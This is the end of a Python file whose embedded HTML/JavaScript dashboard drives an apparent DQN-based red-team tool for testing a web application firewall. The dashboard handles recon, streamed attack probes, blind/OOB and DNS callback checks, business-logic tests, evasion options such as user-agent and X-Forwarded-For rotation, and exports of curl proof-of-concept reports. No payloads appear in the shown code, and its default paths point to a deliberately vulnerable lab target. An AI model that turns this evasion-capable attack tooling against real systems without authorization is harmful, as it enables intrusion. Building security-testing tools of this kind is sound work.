      await fetch("/api/capture/clear", { method: "POST" });
      document.getElementById("k-captured").textContent = "0";
      document.getElementById("run-state").textContent = "Captures cleared";
    };

    function showDetail(roundNo) {
      const p = probeMap.get(roundNo);
      if (!p) return;
      const qHtml = (p.q_ranking || []).length
        ? p.q_ranking.map(q => `${q.selected ? "[PICK] " : "       "}${q.action} (${q.transformation}) = Q:${q.q_value}`).join("\\n")
        : "(No DQN ranking in this step)";
      document.getElementById("inspector").innerHTML = `
        <div><b>${p.method} ${p.endpoint}</b> — HTTP <b>${p.status_code}</b> (${p.verdict}${p.confirmed ? ", confirmed ✓" : ""}, ${p.latency_ms} ms)</div>
        <div style="margin-top:8px;color:#94a3b8">Payload Sent (${p.transformation}):</div>
        <pre>${esc(p.payload_sent)}</pre>
        <div style="margin-top:8px;color:#94a3b8">Black-Box HTTP Body Preview:</div>
        <pre>${esc(p.body_preview || "(empty body)")}</pre>
        <div style="margin-top:8px;color:#94a3b8">Red Team DQN Q(s, a) Ranking:</div>
        <pre>${esc(qHtml)}</pre>
        ${p.poc_curl ? `<div style="margin-top:8px;color:#94a3b8">PoC (curl):</div><pre>${esc(p.poc_curl)}</pre>` : ""}
      `;
    }

    function esc(s) {
      return String(s).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;");
    }

    // Đăng nhập trước (nếu điền auth) rồi trả về session_id; null khi
    // không điền auth; ném lỗi (đã báo lên UI) khi login thất bại.
    // Dùng chung cho nút Recon Target và Launch Attack — trước đây chỉ
    // Launch Attack login nên Recon crawl ẩn danh dù đã điền auth.
    async function loginIfNeeded(target_url) {
      const auth_user = document.getElementById("auth_user").value.trim();
      const auth_pass = document.getElementById("auth_pass").value;
      const auth_token = document.getElementById("auth_token").value.trim();
      if (!auth_user && !auth_pass && !auth_token) return null;
      const login_path = document.getElementById("auth_login").value.trim() || "/api/v1/vulnerable/auth/login/";
      const proxy_prefix = document.getElementById("auth_proxy_prefix").value.trim();
      let lres, ld;
      try {
        lres = await fetch("/api/auth/login", {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          body: JSON.stringify({target_url, login_path, username: auth_user, password: auth_pass, token: auth_token || null, proxy_prefix})
        });
        ld = await lres.json();
      } catch (err) {
        document.getElementById("run-state").textContent = "Login error";
        document.getElementById("inspector").innerHTML = `<div style="color:#fb7185">${esc(err)}</div>`;
        throw err;
      }
      if (!lres.ok) {
        document.getElementById("run-state").textContent = "Login failed";
        document.getElementById("inspector").innerHTML = `<div style="color:#fb7185">${esc(ld.detail || "Login failed")}</div>`;
        throw new Error("Login failed");
      }
      return ld.session_id;
    }

    document.getElementById("btn-recon").onclick = async () => {
      const target_url = document.getElementById("target_url").value.trim();
      const spec_url = document.getElementById("spec_url").value.trim();
      const campaign = document.getElementById("campaign").value;
      const runState = document.getElementById("run-state");
      const btnRecon = document.getElementById("btn-recon");
      runState.textContent = "Reconning...";
      btnRecon.disabled = true;
      try {
        // Đăng nhập trước (nếu điền auth) để crawl trong recon dùng chung
        // phiên — giống nút Launch Attack.
        const auth_session_id = await loginIfNeeded(target_url);
        const res = await fetch("/api/recon", {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          body: JSON.stringify({target_url, spec_url: spec_url || null, campaign, crawl: document.getElementById("crawl").checked, payload_variants: parseInt(document.getElementById("payload_variants").value || "1", 10), auth_session_id})
        });
        const rawText = await res.text();
        let d = {};
        try { d = JSON.parse(rawText); } catch { d = { detail: rawText.slice(0, 200) }; }
        if (!res.ok) {
          runState.textContent = `Error HTTP ${res.status}`;
          document.getElementById("inspector").innerHTML =
            `<div style="color:#fb7185"><b>Recon failed (HTTP ${res.status}):</b></div><pre>${esc(d.detail || rawText)}</pre>`;
          return;
        }
        document.getElementById("k-spec").textContent = `${d.spec_source} (${d.endpoints_discovered} ep / ${d.cases_synthesized} cases)`;
        runState.textContent = d.used_fallback ? "Recon fallback" : "Recon complete";
        const epList = (d.endpoints || []).slice(0, 25)
          .map(e => `${e.method || "GET"} ${e.path || "/"} [${e.primary_category || "GENERAL"}]`)
          .join("\\n");
        document.getElementById("inspector").innerHTML = `
          <div><b>Recon Summary:</b> ${esc(d.spec_source)} — ${d.endpoints_discovered} endpoints, ${d.cases_synthesized} test cases</div>
          <div style="margin-top:8px;color:#94a3b8">Discovered Attack Surface:</div>
          <pre>${esc(epList || "(OpenAPI spec unreachable — blind fallback probes ready)")}</pre>
        `;
      } catch (err) {
        runState.textContent = "Recon error";
        document.getElementById("inspector").innerHTML = `<div style="color:#fb7185">${esc(err)}</div>`;
      } finally {
        btnRecon.disabled = false;
      }
    };

    document.getElementById("btn-stop").onclick = () => {
      if (es) { es.close(); es = null; }
      setAttackRunning(false);
      document.getElementById("run-state").textContent = "Stopped";
    };

    document.getElementById("btn-attack").onclick = async () => {
      if (es) { es.close(); es = null; }
      const target_url = document.getElementById("target_url").value.trim();
      const spec_url = document.getElementById("spec_url").value.trim();
      const strategy = document.getElementById("strategy").value;
      const campaign = document.getElementById("campaign").value;
      const max_attempts = document.getElementById("max_attempts").value;

      // Đăng nhập trước (nếu điền auth): POST /api/auth/login, lấy
      // session_id. Mật khẩu/token KHÔNG đi qua URL của EventSource.
      let auth_session_id = null;
      try {
        auth_session_id = await loginIfNeeded(target_url);
      } catch (err) {
        return;
      }

      const qs = new URLSearchParams({
        target_url,
        strategy,
        campaign,
        max_attempts,
        delay_ms: document.getElementById("delay_ms").value || "0",
        source: document.getElementById("attack-source").value,
        max_cases: "12",
        chain: document.getElementById("chain").value,
        rotate_ua: document.getElementById("rotate_ua").checked ? "true" : "false",
        jitter_ms: document.getElementById("jitter_ms").value || "0",
        xff_rotate: document.getElementById("xff_rotate").checked ? "true" : "false",
        blind: document.getElementById("blind").checked ? "true" : "false",
        oob: document.getElementById("oob").checked ? "true" : "false",
        crawl: document.getElementById("crawl").checked ? "true" : "false",
        payload_variants: document.getElementById("payload_variants").value || "1",
        retries: document.getElementById("retries").value || "1",
        concurrency: document.getElementById("concurrency").value || "1"
      });
      if (spec_url) qs.set("spec_url", spec_url);
      const oob_dns_domain = document.getElementById("oob_dns_domain").value.trim();
      if (oob_dns_domain) {
        qs.set("oob_dns_domain", oob_dns_domain);
        qs.set("oob_dns_port", document.getElementById("oob_dns_port").value || "53");
      }
      if (auth_session_id) qs.set("auth_session_id", auth_session_id);

      document.getElementById("probe-rows").innerHTML = "";
      probeMap.clear();
      blindOobResults.length = 0;
      window.__evalRunMeta = { target_url, strategy, campaign, started_at: new Date().toISOString() };
      document.getElementById("run-state").textContent = "Running...";
      setAttackRunning(true);

      es = new EventSource(`/api/attack/stream?${qs.toString()}`);
      es.addEventListener("start", (ev) => {
        const d = JSON.parse(ev.data);
        window.__evalRunMeta.spec_source = d.recon.spec_source;
        document.getElementById("k-spec").textContent = `${d.recon.spec_source} (${d.recon.cases_selected} cases)`;
      });
      es.addEventListener("probe", (ev) => {
        const p = JSON.parse(ev.data);
        probeMap.set(p.round, p);
        const s = p.summary;
        window.__evalSummary = s;
        document.getElementById("k-sent").textContent = s.sent;
        document.getElementById("k-exploit").textContent = s.exploited;
        document.getElementById("k-pass").textContent = s.passed_waf;
        document.getElementById("k-blocked").textContent = s.blocked;
        document.getElementById("k-429").textContent = s.rate_limited;
        document.getElementById("k-lat").textContent = `${s.avg_latency_ms} ms`;

        const tr = document.createElement("tr");
        tr.onclick = () => showDetail(p.round);
        tr.innerHTML = `
          <td>${p.round}</td>
          <td><b>${esc(p.method)}</b> ${esc(p.endpoint)}</td>
          <td>${esc(p.family)}</td>
          <td>${esc(p.action_id)}</td>
          <td>${p.status_code}</td>
          <td>${p.latency_ms} ms</td>
          <td class="v-${esc(p.verdict)}">${esc(p.verdict)}${p.confirmed ? " ✓" : ""}</td>
        `;
        document.getElementById("probe-rows").appendChild(tr);
        showDetail(p.round);
      });
      es.addEventListener("blind", (ev) => {
        const d = JSON.parse(ev.data);
        blindOobResults.push({ kind: "blind", family: d.family, endpoint: d.endpoint, confirmed: d.confirmed, baseline_ms: d.baseline_ms, delay_s: d.delay_s });
        const line = `Blind ${d.family} ${d.endpoint}: ${d.confirmed ? "CONFIRMED" : "not confirmed"} (baseline ${d.baseline_ms} ms, delay ${d.delay_s}s)`;
        document.getElementById("inspector").innerHTML += `<div><b>Time-based blind</b></div><pre>${esc(line)}</pre>`;
        const tr = document.createElement("tr");
        tr.innerHTML = `<td>blind</td><td><b>—</b> ${esc(d.endpoint)}</td><td>${esc(d.family)}</td><td>time_blind</td><td>—</td><td>${d.baseline_ms} ms</td><td>${d.confirmed ? "CONFIRMED" : "not confirmed"}</td>`;
        document.getElementById("probe-rows").appendChild(tr);
      });
      es.addEventListener("auth", (ev) => {
        const d = JSON.parse(ev.data);
        const line = `Auth: logged_in=${d.logged_in} has_token=${d.has_token}`;
        document.getElementById("inspector").innerHTML += `<div><b>Auth</b></div><pre>${esc(line)}</pre>`;
      });
      es.addEventListener("oob", (ev) => {
        const d = JSON.parse(ev.data);
        blindOobResults.push({ kind: "oob", family: d.family, endpoint: d.endpoint, hit: d.hit, callback_url: d.callback_url || null });
        const line = `OOB ${d.family} ${d.endpoint}: ${d.hit ? "HIT " + d.callback_url : "no hit"}`;
        document.getElementById("inspector").innerHTML += `<div><b>OOB callback</b></div><pre>${esc(line)}</pre>`;
        const tr = document.createElement("tr");
        tr.innerHTML = `<td>oob</td><td><b>—</b> ${esc(d.endpoint)}</td><td>${esc(d.family)}</td><td>oob_callback</td><td>—</td><td>—</td><td>${d.hit ? "HIT" : "no hit"}</td>`;
        document.getElementById("probe-rows").appendChild(tr);
      });
      es.addEventListener("dns_oob", (ev) => {
        const d = JSON.parse(ev.data);
        blindOobResults.push({ kind: "dns_oob", family: d.family, endpoint: d.endpoint, hit: d.hit, dns_name: d.dns_name || null });
        const line = `DNS OOB ${d.family} ${d.endpoint}: ${d.hit ? "HIT " + d.dns_name : "no hit"}`;
        document.getElementById("inspector").innerHTML += `<div><b>DNS OOB</b></div><pre>${esc(line)}</pre>`;
        const tr = document.createElement("tr");
        tr.innerHTML = `<td>dns</td><td><b>—</b> ${esc(d.endpoint)}</td><td>${esc(d.family)}</td><td>dns_oob</td><td>—</td><td>—</td><td>${d.hit ? "HIT" : "no hit"}</td>`;
        document.getElementById("probe-rows").appendChild(tr);
      });
      es.addEventListener("done", (ev) => {
        try { window.__evalSummary = JSON.parse(ev.data); } catch {}
        document.getElementById("run-state").textContent = "Completed";
        setAttackRunning(false);
        es.close();
        es = null;
      });
      es.onerror = () => {
        document.getElementById("run-state").textContent = "Disconnected";
        setAttackRunning(false);
        if (es) { es.close(); es = null; }
      };
    };

    document.getElementById("btn-runs").onclick = async () => {
      try {
        const res = await fetch("/api/runs");
        const d = await res.json();
        const lines = (d.runs || []).map(r => `${r.run_id} | ${r.started_at} | ${r.campaign} | ${r.mode} | ${r.target_url} | ${r.n_results} results${r.resumed_from ? " | resumed from " + r.resumed_from : ""}`).join("\\n");
        document.getElementById("inspector").innerHTML = `<div><b>Run history (${d.count}):</b></div><pre>${esc(lines || "(no runs yet — chạy campaign CLI rồi xem lại ở đây)")}</pre>`;
      } catch (err) {
        document.getElementById("inspector").innerHTML = `<div style="color:#fb7185">${esc(err)}</div>`;
      }
    };

    document.getElementById("btn-ws-probe").onclick = async () => {
      const ws_url = document.getElementById("ws_url").value.trim();
      if (!ws_url) { document.getElementById("run-state").textContent = "Nhập ws_url trước"; return; }
      document.getElementById("run-state").textContent = "Probing WebSocket...";
      try {
        const res = await fetch("/api/ws/probe", {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          body: JSON.stringify({ws_url, payload: "PBL6_WS_PROBE"})
        });
        const d = await res.json();
        if (!res.ok) {
          document.getElementById("run-state").textContent = "WS probe failed";
          document.getElementById("inspector").innerHTML = `<div style="color:#fb7185">${esc(d.detail || "WS probe failed")}</div>`;
          return;
        }
        document.getElementById("run-state").textContent = d.connected ? "WS connected" : "WS failed";
        document.getElementById("inspector").innerHTML = `<div><b>WebSocket probe ${esc(ws_url)}</b></div><pre>${esc(JSON.stringify(d, null, 2))}</pre>`;
      } catch (err) {
        document.getElementById("run-state").textContent = "WS probe error";
        document.getElementById("inspector").innerHTML = `<div style="color:#fb7185">${esc(err)}</div>`;
      }
    };

    document.getElementById("btn-logic").onclick = async () => {
      const target_url = document.getElementById("target_url").value.trim();
      const endpoint = document.getElementById("logic_endpoint").value.trim() || "/api/v1/vulnerable/users/list/";
      const method = document.getElementById("logic_method").value || "GET";
      const proxy_prefix = document.getElementById("logic_proxy_prefix").value.trim();
      const runState = document.getElementById("run-state");
      runState.textContent = "Running logic tests...";
      try {
        const res = await fetch("/api/logic/run", {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          body: JSON.stringify({target_url, endpoint, method, proxy_prefix, tests: ["jwt", "csrf", "race", "price", "mass_assignment"], concurrency: 10})
        });
        const rawText = await res.text();
        let d = {};
        try { d = JSON.parse(rawText); } catch { d = { detail: rawText.slice(0, 300) }; }
        if (!res.ok) {
          runState.textContent = `Logic tests failed (HTTP ${res.status})`;
          document.getElementById("inspector").innerHTML = `<div style="color:#fb7185">${esc(d.detail || rawText)}</div>`;
          return;
        }
        runState.textContent = "Logic tests done";
        const rows = (d.results || []).map(r => `${r.test} ${r.method || ""} ${r.endpoint}: ${r.finding}${r.exploited ? " [EXPLOITED]" : ""}`).join("\\n");
        document.getElementById("inspector").innerHTML = `<div><b>Logic &amp; Business-Logic Tests</b> — ${(d.findings || []).length} finding(s)</div><pre>${esc(rows || "(no results)")}</pre>`;
      } catch (err) {
        runState.textContent = "Logic tests error";
        document.getElementById("inspector").innerHTML = `<div style="color:#fb7185">${esc(err)}</div>`;
      }
    };

    function buildEvalReport() {
      const rows = Array.from(probeMap.values()).map(p => ({
        round: p.round,
        endpoint: `${p.method} ${p.endpoint}`,
        family: p.family,
        action_id: p.action_id,
        status_code: p.status_code,
        baseline_status: p.baseline_status || 0,
        latency_ms: p.latency_ms,
        verdict: p.verdict,
        confirmed: p.confirmed || false,
        poc_curl: p.poc_curl || null,
      }));
      const summary = window.__evalSummary || {
        sent: rows.length,
        blocked: rows.filter(r => r.verdict === "BLOCKED").length,
        rate_limited: rows.filter(r => r.verdict === "RATE_LIMITED").length,
        passed_waf: rows.filter(r => r.verdict === "PASSED_WAF").length,
        exploited: rows.filter(r => r.verdict === "EXPLOITED").length,
        avg_latency_ms: 0,
      };
      const blockRate = summary.sent > 0 ? Number(((summary.blocked + summary.rate_limited) / summary.sent * 100).toFixed(1)) : 0;
      return {
        meta: window.__evalRunMeta || { target_url: document.getElementById("target_url").value.trim() },
        summary: { ...summary, mitigation_rate_pct: blockRate },
        results: rows,
        blind_oob: blindOobResults,
      };
    }

    function downloadTextFile(filename, content, mime) {
      const blob = new Blob([content], { type: mime });
      const a = document.createElement("a");
      a.href = URL.createObjectURL(blob);
      a.download = filename;
      document.body.appendChild(a);
      a.click();
      a.remove();
      setTimeout(() => URL.revokeObjectURL(a.href), 1000);
    }

    document.getElementById("btn-export-json").onclick = () => {
      const rep = buildEvalReport();
      downloadTextFile("waf_eval_report.json", JSON.stringify(rep, null, 2), "application/json");
    };

    document.getElementById("btn-export-md").onclick = () => {
      const rep = buildEvalReport();
      const s = rep.summary;
      const lines = [
        "# WAF Security Evaluation Report",
        "- Target: " + (rep.meta.target_url || ""),
        "- Spec Source: " + (rep.meta.spec_source || "N/A"),
        "- Strategy: " + (rep.meta.strategy || "N/A") + " | Campaign: " + (rep.meta.campaign || "all"),
        "- Summary: Sent=" + s.sent + ", Blocked(403)=" + s.blocked + ", RateLimit(429)=" + s.rate_limited + ", PassedWAF=" + s.passed_waf + ", Exploited=" + s.exploited + ", Mitigation=" + s.mitigation_rate_pct + "%, AvgRTT=" + s.avg_latency_ms + "ms",
        "",
        "| Round | Endpoint | OWASP Family | Action | HTTP (Base) | RTT | Verdict | Confirmed |",
        "| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |",
        ...rep.results.map(r => "| " + r.round + " | " + r.endpoint + " | " + r.family + " | " + r.action_id + " | " + r.status_code + " (" + r.baseline_status + ") | " + r.latency_ms + " ms | " + r.verdict + " | " + (r.confirmed ? "yes" : "no") + " |"),
      ];
      const pocLines = rep.results.filter(r => r.poc_curl).map(r => "### Round " + r.round + " — " + r.endpoint + "\\n```sh\\n" + r.poc_curl + "\\n```");
      if (rep.blind_oob && rep.blind_oob.length) {
        lines.push("", "## Blind / OOB verification", "", ...rep.blind_oob.map(b => "- " + (b.kind === "blind" ? `Blind ${b.family} ${b.endpoint}: ${b.confirmed ? "CONFIRMED" : "not confirmed"} (baseline ${b.baseline_ms} ms)` : b.kind === "dns_oob" ? `DNS OOB ${b.family} ${b.endpoint}: ${b.hit ? "HIT " + b.dns_name : "no hit"}` : `OOB ${b.family} ${b.endpoint}: ${b.hit ? "HIT " + b.callback_url : "no hit"}`)));
      }
      if (pocLines.length) lines.push("", "## Proof-of-Concept (curl)", "", ...pocLines);
      downloadTextFile("waf_eval_report.md", lines.join("\\n"), "text/markdown");
    };
  </script>
</body>
</html>
"""


async def _serve_dual() -> None:
    cfg_ui = uvicorn.Config(app, host=RED_HOST, port=RED_PORT, log_level="info")
    cfg_proxy = uvicorn.Config(capture_app, host=RED_HOST, port=RED_PROXY_PORT, log_level="info")
    await asyncio.gather(uvicorn.Server(cfg_ui).serve(), uvicorn.Server(cfg_proxy).serve())


if __name__ == "__main__":
    asyncio.run(_serve_dual())
